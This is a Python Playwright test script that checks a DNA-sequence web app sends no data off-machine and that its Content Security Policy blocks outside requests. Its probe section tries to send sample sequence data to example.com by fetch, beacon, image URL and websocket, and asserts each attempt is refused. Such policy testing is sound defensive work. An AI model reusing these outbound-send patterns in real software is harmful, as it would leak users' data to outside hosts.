"""Nothing leaves the machine: every request a real session makes, and proof
the browser refuses the ones it should.

Two halves, and both are needed:

1. A session through the ordinary features — open a sample, Find, the
   Enzymes tab, a sequencing walk, map export (SVG and PNG), Save .gb,
   Save .dna, the library and its export — while every request, websocket
   and CSP violation is recorded. Every request must be to the page's own
   origin or the page's own bytes (blob:, data:), and the policy must have
   refused nothing: a violation during ordinary use is a feature the policy
   broke, not a success.
2. Then the policy is tested as a policy: a fetch, a beacon, an image and a
   websocket aimed at another host must each be refused by the browser, and
   none of them may reach the network.

Protein scoring is the one feature that reaches outside, and only to the
hosts in `ori_core::privacy::OUTSIDE_HOSTS`; it is not driven here (drive9
covers it, and needs the network). What this proves is that *without* it,
nothing goes anywhere.

It runs against the RELEASE build, served here from
`target/dx/ori-app/release/web/public`, not against `dx serve`: the dev
server's own page shell imports a Google font and runs inline scripts before
Ori's code is loaded, so a check against it measures dx rather than Ori, and
the thing worth proving is what a user is actually given. Build it first:

    cd ori-app && dx build --release --platform web
    uv run --no-project --with playwright python drive26.py <dir>
"""
import ondrive  # noqa: F401  (first: keeps every file this writes on D:, see ondrive.py)
import asyncio, functools, http.server, json, os, sys, threading
from urllib.parse import urlparse
from playwright.async_api import async_playwright

OUT = sys.argv[1]
ROOT = os.path.join(os.path.dirname(__file__), "..", "..", "target", "dx", "ori-app", "release", "web", "public")
PORT = 8126
BASE = f"http://localhost:{PORT}"


def serve_release():
    if not os.path.exists(os.path.join(ROOT, "index.html")):
        sys.exit("no release build: run `dx build --release --platform web` in ori-app first")
    class Quiet(http.server.SimpleHTTPRequestHandler):
        extensions_map = {**http.server.SimpleHTTPRequestHandler.extensions_map,
                          ".wasm": "application/wasm", ".js": "text/javascript"}

        def log_message(self, *a):
            pass
    handler = functools.partial(Quiet, directory=ROOT)
    srv = http.server.ThreadingHTTPServer(("localhost", PORT), handler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv

# Recorded in the page before any of Ori's code runs, so a violation during
# start-up is caught too.
WATCH = """
window.__csp = [];
document.addEventListener('securitypolicyviolation', e => {
  window.__csp.push({directive: e.effectiveDirective, blocked: e.blockedURI});
});
"""


async def save(pg, click):
    async with pg.expect_download() as dl:
        await click()
    d = await dl.value
    await d.save_as(f"{OUT}/{d.suggested_filename}")
    return d.suggested_filename


async def tab(pg, name):
    await pg.get_by_role("button", name=name, exact=True).click()
    await pg.wait_for_timeout(350)


async def main():
    srv = serve_release()
    origin = urlparse(BASE).netloc
    res = {}
    async with async_playwright() as pw:
        b = await pw.chromium.launch(channel="msedge", headless=True)
        ctx = await b.new_context(viewport={"width": 1700, "height": 1300}, accept_downloads=True)
        await ctx.add_init_script(WATCH)
        pg = await ctx.new_page()

        errors, requests, sockets = [], [], []
        pg.on("pageerror", lambda e: errors.append(str(e)))
        pg.on("console", lambda m: m.type == "error" and errors.append(m.text))
        # The page's own requests only: the context also sees the browser's
        # download bubble (edge://downloads-hub/...), which is not the page.
        pg.on("request", lambda r: requests.append(r.url))
        pg.on("websocket", lambda w: sockets.append(w.url))
        # A request event fires before the policy drops a request, so it is not
        # evidence of anything leaving. A route is: it is reached only by what
        # got past the renderer's checks and onto the network.
        reached = []

        async def catch(route):
            reached.append(route.request.url)
            await route.abort()
        await ctx.route("**://example.com/**", catch)

        # ---- 1. an ordinary session -----------------------------------------
        await pg.goto(f"{BASE}/?sample=pbr322")
        await pg.wait_for_selector("path.feature", timeout=60000)
        await pg.wait_for_timeout(800)

        csp = await pg.evaluate(
            "document.querySelector('meta[http-equiv=\"Content-Security-Policy\"]')?.content ?? null")
        res["policy_in_head"] = csp is not None
        res["policy"] = csp

        downloads = []
        await tab(pg, "Find")
        await pg.locator(".panel input.mono.wide").first.fill("GAATTC")
        await pg.wait_for_timeout(1000)
        await tab(pg, "Enzymes")
        await tab(pg, "Primers")
        await pg.get_by_role("button", name="Design a sequencing walk").click()
        await pg.wait_for_timeout(800)
        await tab(pg, "Features")

        for name in ["SVG", "PNG"]:
            downloads.append(await save(pg, lambda n=name: pg.locator(".map-export").get_by_role("button", name=n).click()))
            await pg.wait_for_timeout(400)
        downloads.append(await save(pg, lambda: pg.get_by_role("button", name="Save .gb").click()))
        downloads.append(await save(pg, lambda: pg.get_by_role("button", name=".dna", exact=True).click()))

        await tab(pg, "Library")
        await pg.get_by_role("button", name="Add the one on screen").click()
        await pg.wait_for_timeout(500)
        downloads.append(await save(pg, lambda: pg.get_by_role("button", name="Export library").click()))
        res["downloads"] = downloads

        # Reload: the library is read back from storage, and the policy has to
        # go in again on a fresh page.
        await pg.reload()
        await pg.wait_for_selector("path.feature", timeout=60000)
        await pg.wait_for_timeout(800)

        violations_in_use = await pg.evaluate("window.__csp")
        # A reload clears the page's own list, so the first half's violations
        # are collected from the console as well.
        csp_console = [e for e in errors if "Content Security Policy" in e]

        def outside(u):
            p = urlparse(u)
            return p.scheme not in ("blob", "data") and p.netloc != origin

        res["requests"] = len(requests)
        res["outside_requests"] = sorted({u for u in requests if outside(u)})
        res["outside_sockets"] = sorted({u for u in sockets if urlparse(u).netloc != origin})
        res["violations_in_use"] = violations_in_use + csp_console

        # ---- 2. the policy refuses what it should ---------------------------
        sockets_before = len(sockets)
        probe = await pg.evaluate("""async () => {
          window.__csp = [];
          const out = {};
          try { await fetch('https://example.com/seq', {method: 'POST', body: 'GAATTC', mode: 'no-cors'}); out.fetch = 'sent'; }
          catch (e) { out.fetch = 'refused'; }
          // sendBeacon answers true and is blocked afterwards, and a WebSocket
          // is constructed and then fails: their return values say nothing.
          // The violations and the route below are what show they were refused.
          try { navigator.sendBeacon('https://example.com/b', 'GAATTC'); } catch (e) {}
          out.image = await new Promise(ok => {
            const i = new Image();
            i.onload = () => ok('loaded'); i.onerror = () => ok('refused');
            i.src = 'https://example.com/p.png?GAATTC';
          });
          try { new WebSocket('wss://example.com/s'); } catch (e) {}
          await new Promise(r => setTimeout(r, 500));
          out.violations = window.__csp.map(v => v.directive);
          return out;
        }""")
        res["probe"] = probe
        res["probe_reached_network"] = reached + [u for u in sockets[sockets_before:] if "example.com" in u]

        await pg.screenshot(path=f"{OUT}/26-session.png")
        res["errors_other_than_probe"] = [
            e for e in errors if "example.com" not in e and "Content Security Policy" not in e]
        await b.close()
    srv.shutdown()

    print(json.dumps(res, indent=1))

    ok = (
        res["policy_in_head"]
        and "connect-src 'self'" in (res["policy"] or "")
        and len(res["downloads"]) == 5
        and res["requests"] > 0
        and not res["outside_requests"]
        and not res["outside_sockets"]
        and not res["violations_in_use"]
        and res["probe"]["fetch"] == "refused"
        and res["probe"]["image"] == "refused"
        # fetch, beacon and websocket are each a connect-src refusal; the image
        # is img-src. Four attempts, four refusals.
        and res["probe"]["violations"].count("connect-src") == 3
        and res["probe"]["violations"].count("img-src") == 1
        and not res["probe_reached_network"]
        and not res["errors_other_than_probe"]
    )
    print("PASS" if ok else "FAIL")
    sys.exit(0 if ok else 1)


asyncio.run(main())
